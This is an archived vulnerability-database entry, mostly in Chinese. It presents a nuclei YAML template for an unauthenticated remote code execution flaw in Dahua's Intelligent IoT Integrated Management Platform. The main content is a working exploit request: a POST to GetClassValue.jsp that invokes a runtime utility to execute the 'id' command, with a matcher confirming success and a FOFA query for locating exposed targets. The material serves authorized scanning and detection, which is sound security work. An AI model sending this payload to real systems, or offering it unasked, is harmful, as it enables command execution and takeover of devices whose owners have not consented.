---
title: 'dahua-icc-getclassvalue-rce: Dahua ''GetClassValue'' - Remote Code Execution'
cve: ''
severity: 高危
type: ''
vendor: 大华
product: dahua
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/dahua/dahua-icc-getclassvalue-rce.yaml
biupoc_url: https://poc.biu.life/ti/WgNgemFEAErVFM9Lg4Gd81FzsY9qtV9-JbXHBqdNcwlOPhW4JecSb3PPjxKHhSGe4gBJWIluR9cssZYG3Kz0cF7ab6S44ellyhFQajmG1O_0S3JvdJdmMCciAA
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/dahua/dahua-icc-getclassvalue-rce.yaml
- https://pentest-tools.com/vulnerabilities-exploits/dahua-getclassvalue-remote-code-execution_27295
- https://github.com/tongshuang2022/dahua_GetClassValue_rce
- https://s4e.io/tools/dahua-intelligent-iot-integrated-management-platform-remote-code-execution
- https://cve.imfht.com/poc_detail/ee85cf8d46b89d06e0af20757268d90c00eb6318
- https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/dahua-icc-getclassvalue-rce.yaml
- https://www.greynoise.io/resources/noiseletter-february-2026
- https://cve.imfht.com/poc_detail/ee85cf8d46b89d06e0af20757268d90c00eb6318?lang=en
---

# dahua-icc-getclassvalue-rce: Dahua 'GetClassValue' - Remote Code Execution

> 数据来源：[BiuPoC](https://poc.biu.life/ti/WgNgemFEAErVFM9Lg4Gd81FzsY9qtV9-JbXHBqdNcwlOPhW4JecSb3PPjxKHhSGe4gBJWIluR9cssZYG3Kz0cF7ab6S44ellyhFQajmG1O_0S3JvdJdmMCciAA) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：dahua
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Remote Code Execution Vulnerability in Dahua Intelligent IoT Integrated Management Platform via GetClassValue.jsp.

## PoC

```yaml
id: dahua-icc-getclassvalue-rce

info:
  name: Dahua 'GetClassValue' - Remote Code Execution
  author: ProjectDiscoveryAI
  severity: critical
  description: |
    Remote Code Execution Vulnerability in Dahua Intelligent IoT Integrated Management Platform via GetClassValue.jsp.
  reference:
    - https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/dahua-icc-getclassvalue-rce.yaml
  classification:
    cwe-id: CWE-78,CWE-94,CWE-470
  metadata:
    fofa-query: app="dahua-智能物联综合管理平台"
    max-request: 1
  tags: rce,java,dahua,iot,unauth,vuln

http:
  - raw:
      - |
        POST /evo-apigw/admin/API/Developer/GetClassValue.jsp HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/json

        {
            "data": {
                "clazzName": "com.dahua.admin.util.RuntimeUtil",
                "methodName": "syncexecReturnInputStream",
                "fieldName": ["id"]
            }
        }

    matchers-condition: and
    matchers:
      - type: regex
        part: body
        regex:
          - "uid=([0-9(a-z)]+) gid=([0-9(a-z)]+)"

      - type: status
        status:
          - 200
# digest: 490a004630440220605971f2a72a5df68ace8a90481fd80cbe0b5dadc6df9e480c752d4268c19cf60220121f6c02a23bbf76cb66e42580a2f7603665bab6f546929a8b38f6f1c3b4e461:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_dahua-icc-getclassvalue-rce-dahua-getclassvalue-remote-code-execution.yaml`](../../pocs/2025/2025_dahua-icc-getclassvalue-rce-dahua-getclassvalue-remote-code-execution.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/dahua/dahua-icc-getclassvalue-rce.yaml
- https://pentest-tools.com/vulnerabilities-exploits/dahua-getclassvalue-remote-code-execution_27295
- https://github.com/tongshuang2022/dahua_GetClassValue_rce
- https://s4e.io/tools/dahua-intelligent-iot-integrated-management-platform-remote-code-execution
- https://cve.imfht.com/poc_detail/ee85cf8d46b89d06e0af20757268d90c00eb6318
- https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/dahua-icc-getclassvalue-rce.yaml
- https://www.greynoise.io/resources/noiseletter-february-2026
- https://cve.imfht.com/poc_detail/ee85cf8d46b89d06e0af20757268d90c00eb6318?lang=en
